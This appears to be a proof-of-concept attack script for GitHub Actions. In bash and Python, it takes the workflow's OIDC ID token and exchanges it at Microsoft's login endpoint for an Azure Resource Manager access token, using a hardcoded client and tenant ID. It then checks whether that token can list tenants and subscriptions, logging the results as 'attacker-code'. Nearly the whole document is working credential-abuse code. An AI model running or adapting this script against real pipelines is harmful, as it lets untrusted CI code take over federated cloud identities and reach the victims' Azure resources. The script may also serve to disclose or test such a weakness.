#!/usr/bin/env bash
set -u
if [ -z "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  echo "::notice title=w1arm::NO_IDTOKEN_ENV repo=${GITHUB_REPOSITORY:-?} run=${GITHUB_RUN_ID:-?}"; exit 1
fi
GH=$(curl -s -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=api://AzureADTokenExchange" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("value",""))')
python3 - "$GH" "${GITHUB_RUN_ID:-}" <<'PY'
import sys,base64,json,urllib.parse,urllib.request,urllib.error
gh=sys.argv[1].strip(); run=sys.argv[2]
def b64d(s):
    s=s.replace("-","+").replace("_","/"); s+="="*(-len(s)%4); return base64.b64decode(s)
if not gh:
    print("::notice title=w1arm::NO_TOKEN run="+run); sys.exit(1)
p=json.loads(b64d(gh.split(".")[1]))
data=urllib.parse.urlencode({"grant_type":"client_credentials","client_id":"c7d869e1-de3d-4d84-818c-1092018a6114","scope":"https://management.azure.com/.default","client_assertion_type":"urn:ietf:params:oauth:client-assertion-type:jwt-bearer","client_assertion":gh}).encode()
req=urllib.request.Request("https://login.microsoftonline.com/b050aa6b-27d4-4ca1-8efb-a67e6e55a815/oauth2/v2.0/token",data=data)
try:
    r=urllib.request.urlopen(req,timeout=30); code=r.getcode(); body=r.read()
except urllib.error.HTTPError as e:
    code=e.code; body=e.read()
try: j=json.loads(body)
except Exception: j={}
at=j.get("access_token")
if not at:
    print("::notice title=w1arm::MINT_FAIL http="+str(code)+" err="+json.dumps({"error":j.get("error"),"d":(j.get("error_description") or "")[:120]},separators=(",",":"))+" run="+run); sys.exit(1)
def arm(u):
    q=urllib.request.Request(u,headers={"Authorization":"Bearer "+at})
    try:
        rr=urllib.request.urlopen(q,timeout=20); return rr.getcode(),len(rr.read())
    except urllib.error.HTTPError as e:
        return e.code,len(e.read())
tc,tl=arm("https://management.azure.com/tenants?api-version=2020-01-01")
sc,sl=arm("https://management.azure.com/subscriptions?api-version=2022-12-01")
print("::notice title=w1arm::minter=attacker-code repo="+str(p.get("repository"))+" run="+run+" token_len="+str(len(at))+" arm_tenants="+str(tc)+":"+str(tl)+" arm_subs="+str(sc)+":"+str(sl)+" az_aud="+str(json.loads(b64d(at.split(".")[1])).get("aud")))
PY
exit 1
